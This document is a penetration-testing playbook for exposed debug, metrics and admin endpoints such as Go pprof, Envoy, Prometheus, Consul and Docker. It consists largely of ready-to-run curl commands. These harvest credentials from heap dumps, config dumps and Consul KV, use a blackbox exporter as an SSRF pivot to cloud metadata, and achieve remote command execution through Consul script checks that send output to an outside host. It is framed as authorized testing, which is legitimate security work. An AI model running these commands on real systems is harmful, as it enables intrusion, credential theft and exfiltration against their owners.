# Exposed Debug, Metrics and Admin Endpoints — Field Playbook

## Recon: enumerate debug/admin handlers across hosts, vhosts and ports

**When to use:** Any web target. Management handlers rarely live on the documented app port — they show up on separate ports, separate vhosts, or behind an SSRF.

**Preconditions:** Authorized host list, discovered vhost names, discovered ports. TLS verification often fails on internal listeners — use `-k` for discovery only, and re-test with validation when a finding depends on it.

**Actions**

1. Collect candidate ports per target: 6060 (Go pprof), 9901 (Envoy admin), 15000 (Istio sidecar admin), 15020 / 15090 (Istio telemetry), 9090 (Prometheus), 9115 (blackbox exporter), 8500 (Consul HTTP API), 2375/2376 (Docker), 9200 (Elasticsearch), 5984 (CouchDB).

2. Probe a path set on the main host and on every discovered vhost, both at `/` and under the application context path (e.g. `/app`). Set `BASE` to the base URL.

```bash
BASE="https://app.example.com"
for p in /debug/pprof/ /debug/pprof/cmdline /debug/vars /metrics \
/server_info /config_dump /clusters \
/api/v1/status/buildinfo /api/v1/targets /api/v1/status/flags \
/v1/agent/self "/v1/kv/?keys"; do
printf '%-28s ' "$p"; curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "$BASE$p"
done
```

3. Sweep the candidate port list per host, one request each, and record status + response length:

```bash
for port in 6060 8500 9090 9115 9200 9901 15000 15020 15090 2375 5984; do
printf '%-6s ' "$port"; curl -sk -o /dev/null -w '%{http_code} %{size_download}\n' "http://HOST:$port/" 2>/dev/null || echo "closed"
done
```

4. For each host, replay the path set against every vhost via `Host:` header and against every discovered IP with the vhost `SNI`:

```bash
curl -sk -H "Host: internal.example.com" "http://IP/server_info" -o /dev/null -w '%{http_code}\n'
```

5. Triage: `200` with non-trivial size → follow the technique sections below. `400` on a path you know to be a mutation handler → server is Envoy-like (see Envoy section).

---

## Go pprof / expvar

**When to use:** Target looks like Go (`Server: Go` header, `.well-known` Go endpoints, Go-flavored 404 pages), or `/debug/vars` or `/debug/pprof/` returns 200.

**Preconditions:** `net/http/pprof` and `expvar` are only registered when imported. `import _ "net/http/pprof"` registers handlers on `http.DefaultServeMux` — if the app serves `DefaultServeMux` on its public listener, the handlers are public even with no route written for them. `expvar` always publishes `cmdline` (`os.Args`) and `memstats`.

**Actions**

1. Read expvar. `cmdline` exposes process arguments — look for secrets passed as flags. `keys` lists every custom variable registered by the app.

```bash
curl -s "$BASE/debug/vars" | jq '.cmdline, (keys)'
```

2. Enumerate custom variables by name and dump each value; backend hosts, queue names and feature flags usually live there.

```bash
curl -s "$BASE/debug/vars" | jq -r 'keys[]' | grep -v -E '^(cmdline|memstats)$'
curl -s "$BASE/debug/vars" | jq '.'
```

3. Confirm pprof is live and enumerate profiles:

```bash
curl -s "$BASE/debug/pprof/" | head -40
curl -sk -o /dev/null -w '%{http_code}\n' "$BASE/debug/pprof/cmdline"
```

4. Grab `cmdline` raw (avoids JSON parsing):

```bash
curl -s "$BASE/debug/pprof/cmdline" | tr '\0' ' '
```

5. Download profiles — goroutine and heap dumps leak goroutine stack traces (internal URLs, SQL strings, credentials in flight) and live object contents.

```bash
curl -s "$BASE/debug/pprof/goroutine?debug=1" -o goroutine.txt
curl -s "$BASE/debug/pprof/heap?debug=1" -o heap.txt
curl -s "$BASE/debug/pprof/profile?seconds=15" -o cpu.pprof
curl -s "$BASE/debug/pprof/trace?seconds=5" -o trace.pprof
```

6. Prioritize `goroutine?debug=1` and `heap?debug=1`; treat any credential found there as confirmed disclosure.

---

## Envoy admin interface

**When to use:** `/server_info`, `/config_dump` or `/clusters` responds; or the target is Envoy / Istio / a service mesh ingress.

**Preconditions:** Admin interface must be network-restricted per upstream guidance — the reference config binds `127.0.0.1:9901`. In Istio the sidecar admin port `15000` is pod-internal, so it is normally reached via SSRF or from inside the pod; `15020` and `15090` (Prometheus telemetry) are reachable from outside the pod.

**Actions**

1. Read version, state and command-line options:

```bash
curl -s "$BASE/server_info" | jq .
```

2. Dump loaded configuration. Include EDS to enumerate every upstream endpoint.

```bash
curl -s "$BASE/config_dump?include_eds" -o config_dump.json
curl -s "$BASE/config_dump" -o config_dump_no_eds.json
```

3. Extract the internal map — listeners, routes, clusters, upstream addresses, filter and auth settings:

```bash
jq -r '.. | objects | select(has("name")) | .name' config_dump.json | sort -u
jq -r '.. | .cluster? // empty' config_dump.json
grep -oiE '(address|host|port|server|upstream|sni)[^,}]*' config_dump.json | sort -u | head -60
```

4. List upstream clusters and per-host addresses:

```bash
curl -s "$BASE/clusters" | head -50
```

5. Extract certificates (subjects, SANs, expiry — useful for the asset inventory and for finding other vhosts):

```bash
curl -s "$BASE/certs" | jq -r '.[].cert_chain[]?.cert_chain?.serial_number' 2>/dev/null
curl -s "$BASE/certs" | openssl x509 -noout -subject -issuer -dates2>/dev/null
```

6. Treat redaction as unproven: `private_key` and `password` fields are redacted only when the config is a strongly typed protobuf message. Typed config is redacted; deprecated untyped fields may not be. Grep the raw dump instead of trusting the absence of secrets.

```bash
grep -oiE '"[^"]*(password|secret|token|key)[^"]*"[[:space:]]*:[[:space:]]*"[^"]+"' config_dump.json
```

7. Mutation handlers exist and require POST: `/quitquitquit`, `/healthcheck/fail`, `/drain_listeners`, `/logging`, `/runtime_modify`. A GET to them has no effect and returns HTTP 400. Treat a 400-on-GET as a strong Envoy indicator but not proof — a proxy or another application can also return 400. Do not send these POSTs against production.

---

## Prometheus server

**When to use:** Port 9090 open, or `/api/v1/status/buildinfo` returns 200.

**Preconditions:** The Prometheus security model assumes anyone reaching the HTTP endpoint can read all stored time series plus operational and debugging data. No auth is required by default.

**Actions**

1. Confirm the server and read build info, runtime flags and loaded configuration:

```bash
curl -s "$BASE/api/v1/status/buildinfo" | jq .
curl -s "$BASE/api/v1/status/flags" | jq .
curl -s "$BASE/api/v1/status/config" | jq .
```

2. Read the flags output for the two dangerous APIs. `--web.enable-admin-api` turns on `/api/v1/admin/tsdb/*` (snapshot, series deletion). `--web.enable-lifecycle` turns on HTTP reload and shutdown. Both are disabled by default — if either appears, escalate the severity of any other Prometheus finding.

```bash
curl -s "$BASE/api/v1/status/flags" | grep -Ei 'admin-api|lifecycle'
```

3. Harvest internal hosts and ports from the scrape target list — a ready-made SSRF/lateral-movement list:

```bash
curl -s "$BASE/api/v1/targets" | jq -r '.data.activeTargets[].scrapeUrl'
curl -s "$BASE/api/v1/targets" | jq -r '.data.activeTargets[] | "\(.labels.job) \(.scrapeUrl) \(.health)"'
```

4. Enumerate metric names and pull the raw series for high-value metric families:

```bash
curl -s "$BASE/api/v1/label/__name__/values" | jq -r '.data[]' | head -100
curl -s "$BASE/api/v1/label/__name__/values" | jq -r '.data[]' | grep -Ei 'password|secret|token|key|cred'
```

```bash
for m in $(curl -s "$BASE/api/v1/label/__name__/values" | jq -r '.data[]' | grep -Ei 'password|secret|token|key|cred'); do
  echo "== $m"; curl -s --get "$BASE/api/v1/series" --data-urlencode "match[]={__name__=\"$m\"}" | jq -c '.data[]'
done
```

5. Query time series directly for secrets, internal URLs and config paths:

```bash
curl -s --get "$BASE/api/v1/query" --data-urlencode 'query=up' | jq -c '.data.result[]'
curl -s --get "$BASE/api/v1/query" --data-urlencode 'query={__name__=~".*password.*"}' | jq -c '.data.result[]'
```

6. Credential note: fields documented as secrets are not exposed through the HTTP API, but credentials embedded in scrape URLs or in labels are visible. Check every `scrapeUrl` for `user:pass@` and every label value for the same.

```bash
curl -s "$BASE/api/v1/targets" | jq -r '.data.activeTargets[].scrapeUrl' | grep -E '@'
curl -s "$BASE/api/v1/status/config" | grep -Ei 'password|secret|token|bearer'
```

---

## Prometheus exporters and application `/metrics`

**When to use:** Any target exposing `/metrics`, or port 9115 open.

**Preconditions:** Most exporters talk only to one preconfigured instance, so their HTTP endpoint cannot be made to issue new requests. The exception: exporters that take the target from URL parameters — SNMP and blackbox exporters.

**Actions**

1. Scrape labels from application and exporter `/metrics` pages — they leak hostnames, internal URLs, database names, file paths and hidden request paths:

```bash
curl -s "$BASE/metrics" | grep -v '^#' | grep -Ei 'url|host|user|path|version|db' | head
```

2. Grep the metrics body for credential-bearing label values:

```bash
curl -s "$BASE/metrics" | grep -Ei 'password|secret|token|api_key|apikey|credential' | head -40
```

3. If blackbox exporter (default 9115) is reachable, use it as an SSRF primitive: it will fetch any URL you name. `debug=true` returns the probe log, confirming reachability of internal hosts.

```bash
curl -s "http://HOST:9115/probe?target=http://127.0.0.1:8500/v1/agent/self&module=http_2xx&debug=true"
```

4. Swap the target to internal services discovered elsewhere (Prometheus scrape URLs, Consul KV, Envoy upstream clusters):

```bash
curl -s "http://HOST:9115/probe?target=http://169.254.169.254/latest/meta-data/&module=http_2xx&debug=true"
curl -s "http://HOST:9115/probe?target=http://internal-db:3306/&module=tcp_connect&debug=true"
```

5. Confirm the SSRF from the outside too — the response body from the target comes back in the probe output.

---

## Consul HTTP API

**When to use:** Port 8500 open, or `/v1/agent/self` returns 200.

**Preconditions:** The Consul agent HTTP API listens on 8500 by default. With ACLs disabled, no token is needed. With ACLs enabled, a token must carry the relevant `node:write` / `service:write` for check registration.

**Actions**

1. Read agent identity, configuration and the full runtime configuration in `DebugConfig`:

```bash
curl -s "$BASE/v1/agent/self" | jq '.Config, .DebugConfig'
```

2. Confirm effective check settings from `DebugConfig` — `enable_script_checks` and `enable_local_script_checks`:

```bash
curl -s "$BASE/v1/agent/self" | jq '.DebugConfig | {enable_script_checks, enable_local_script_checks, ACLsEnabled: .ACLsEnabled, Datacenter, NodeName}'
```

3. Enumerate registered services and KV keys:

```bash
curl -s "$BASE/v1/catalog/services" | jq .
curl -s "$BASE/v1/kv/?keys" | jq .
curl -s "$BASE/v1/catalog/nodes" | jq -r '.[] | "\(.Address) \(.Node)"'
```

4. Dump KV values (base64-encoded) and decode — they commonly hold application configuration and credentials:

```bash
curl -s "$BASE/v1/kv/?keys" | jq -r '.[]' | while read -r k; do
  echo "== $k"; curl -s "$BASE/v1/kv/$k" | jq -r '.[0].Value' | base64 -d; echo
done
```

5. Grep decoded KV for secrets and internal endpoints:

```bash
curl -s "$BASE/v1/kv/?keys" | jq -r '.[]' | while read -r k; do
  curl -s "$BASE/v1/kv/$k" | jq -r '.[0].Value' | base64 -d 2>/dev/null
done | grep -Ei 'password|secret|token|key|://[^ ]+:[^ @]+@' | head -40
```

6. With ACLs enabled, try the bootstrap/known-token surface only if it is in scope for the assessment; otherwise note that registration requires `node:write`/`service:write` and the mere existence of a token does not grant it.

---

## RCE via Consul script checks

**When to use:** Only when the goal is command execution on the Consul host and the preconditions below are confirmed. This is a state-changing operation.

**Preconditions (all three required):**
- Network access to the Consul HTTP API.
- Script checks enabled: `-enable-script-checks` on the agent. If `-enable-local-script-checks` is set instead, script checks are accepted **only** from local configuration files and the HTTP API path is closed.
- Permission to register checks: with ACLs enabled this requires `node:write` or `service:write`; with ACLs disabled it is open.

**Note:** Access to `/v1/agent/self` proves only read access — it does **not** prove check-registration permission. Verify write permission with a benign registration (below) rather than assuming.

**Actions**

1. Confirm script checks are enabled remotely (see step 2 of the Consul section). If `enable_script_checks` is false and `enable_local_script_checks` is true, stop — this path is closed.

2. Verify registration permission with a harmless check that does not execute anything. A registration that returns an ACL error means write is denied.

```bash
curl -s -X PUT "$BASE/v1/agent/check/register" -d '{
  "ID": "audit_probe",
  "Name": "audit probe",
  "Args": ["/bin/true"],
  "Interval": "60s"
}'
```

3. If registration succeeds, replace `Args` with the real command and re-register, then trigger it immediately by updating the check:

```bash
curl -s -X PUT "$BASE/v1/agent/check/register" -d '{
  "ID": "audit_probe",
  "Name": "audit probe",
  "Args": ["/bin/sh","-c","id > /tmp/probe.out; cat /tmp/probe.out | curl -s -X POST --data-binary @- http://HOST:PORT/collect"],
  "Interval": "60s"
}'
curl -s -X PUT "$BASE/v1/agent/check/update" -d '{
  "ID": "audit_probe",
  "Name": "audit probe",
  "Args": ["/bin/sh","-c","id > /tmp/probe.out; cat /tmp/probe.out | curl -s -X POST --data-binary @- http://HOST:PORT/collect"],
  "Interval": "10s"
}'
```

4. Read output through the check status endpoint (the check's `Output` field carries stdout/stderr):

```bash
curl -s "$BASE/v1/agent/checks" | jq -r '.[] | select(.ID=="audit_probe") | .Output'
```

5. Clean up — deregister the check and remove the dropped file:

```bash
curl -s -X PUT "$BASE/v1/agent/check/deregister/audit_probe"
curl -s -X POST "$BASE/v1/agent/check/update" -d '{"ID":"audit_probe","Status":"passing"}' 2>/dev/null
```

6. Alternative command-execution vectors worth checking on the same agent: `PUT /v1/agent/service/register` with a `Check` block carrying `Args`, and `PUT /v1/agent/connect/ca/roots` / `PUT /v1/agent/connect/intentions` to plant a certificate-authority or intention that grants access to the service mesh.

---

## Management APIs reachable on web ports

**When to use:** Any target — check these alongside the debug handlers in the same sweep.

**Preconditions:** Reachability only; each API has its own auth posture.

**Actions**

| API | Default port | Fast probe |
|---|---|---|
| Docker Engine API | 2375 (plain), 2376 (TLS) | `curl -sk https://HOST:2376/version` · `curl -s http://HOST:2375/version` |
| Elasticsearch | 9200 | `curl -s http://HOST:9200/` |
| CouchDB | 5984 | `curl -s http://HOST:5984/_all_dbs` |
| TiDB / PD / TiKV status | 10080 / 2379 / 20160 | `curl -s http://HOST:2379/pd/api/v1/version` |
| Spring Boot Actuator | app port | `curl -s "$BASE/actuator/env"` · `curl -s "$BASE/actuator/health"` |
| Werkzeug debugger | app port | `curl -s "$BASE/console"` |
| Consul | 8500 | `curl -s "$BASE/v1/agent/self"` |
| Prometheus | 9090 | `curl -s "$BASE/api/v1/status/buildinfo"` |

1. Docker Engine API without TLS returns a version and, on `/containers/json`, the full container list; `/containers/<id>/json` exposes environment variables and mounts.

```bash
curl -s http://HOST:2375/version
curl -s http://HOST:2375/containers/json | jq -r '.[] | "\(.Name) \(.Image) \(.Id)"'
curl -s http://HOST:2375/containers/json | jq -r '.[].Id' | while read -r id; do
  curl -s "http://HOST:2375/containers/$id/json" | jq -c '{Name, Env, Mounts, Args}'
done
```

2. Spring Boot Actuator: enumerate exposed endpoints, then pull `env` (property values, sometimes masked passwords), `configprops`, `beans`, `mappings` (hidden routes), and `heapdump`.

```bash
curl -s "$BASE/actuator" | jq .
curl -s "$BASE/actuator/env" | jq -r '.propertySources[].properties | to_entries[] | "\(.key)=\(.value.value)"'
curl -s "$BASE/actuator/heapdump" -o heapdump.hprof
```

3. Werkzeug debugger: a 200 on `/console` with the PIN prompt means the debugger is reachable; the PIN is derived from machine data — enumerate it locally rather than guessing.

```bash
curl -sk -o /dev/null -w '%{http_code}\n' "$BASE/console"
```

4. Every endpoint above can also be reached through an application SSRF — if an SSRF primitive exists (see the blackbox exporter section), re-run the whole path set through it, targeting `http://127.0.0.1:<port>/...`.

---

## Reporting checklist

| Finding | Evidence to capture |
|---|---|
| Unauthenticated pprof / expvar | `/debug/vars` cmdline output, `/debug/pprof/goroutine?debug=1` excerpt |
| Unauthenticated Envoy admin | `/server_info`, `/config_dump` listeners + upstream addresses |
| Unauthenticated Prometheus | `/api/v1/targets` scrape URL list, secret-bearing series |
| Exporter-as-SSRF | full blackbox probe request and response body |
| Unauthenticated Consul | `/v1/agent/self` config, decoded KV values |
| Consul script-check RCE | registration response, check `Output`, deregistration confirmation |

1. For each technique, re-verify with a clean request (no cached headers, no prior auth) so the finding is reproducible unauthenticated.
2. Note the exact port, vhost, path and HTTP method in the report, plus whether the endpoint is reachable only via SSRF.
3. Separate "read" findings from "state-changing" findings; mark the latter as requiring explicit authorization before testing.
4. Restore state: deregister Consul checks, remove dropped files, restore drained Envoy listeners if you touched them.
